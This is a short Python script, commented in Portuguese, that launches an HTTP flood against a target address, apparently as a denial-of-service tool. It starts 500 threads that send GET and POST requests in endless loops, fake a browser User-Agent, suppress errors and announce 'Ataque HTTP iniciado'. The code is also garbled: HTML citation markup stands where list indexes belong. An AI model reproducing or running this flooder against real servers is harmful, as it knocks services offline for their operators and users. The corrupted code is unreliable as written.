import threading
import requests
import time

# Configuração
URL = "http://192.168.1.100:80/" # Substitua pelo IP/teste real
THREADS = 500 # Quantidade de conexões simultâneas
METODOS = ["GET", "POST"]
HEADERS = {
"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
"Accept": "text/html,application/xhtml+xml",
"Connection": "keep-alive"
}
PAYLOAD = {"test": "123"} # Corpo para POST (se usar)

def atacar():
while True:
try:
metodo = METODOS<span class="citation-group citation-pending"><span class="citation-pill">0</span></span> if threading.current_thread().ident % 3!= 0 else METODOS<span class="citation-group citation-pending"><span class="citation-pill">1</span></span>
if metodo == "GET":
requests.get(URL, headers=HEADERS, timeout=0.5)
else:
requests.post(URL, data=PAYLOAD, headers=HEADERS, timeout=0.5)
except:
pass # Ignora erros de tempo

# Iniciar threads
for _ in range(THREADS):
threading.Thread(target=atacar, daemon=True).start()
print(f"Ataque HTTP iniciado em {URL} com {THREADS} threads.")
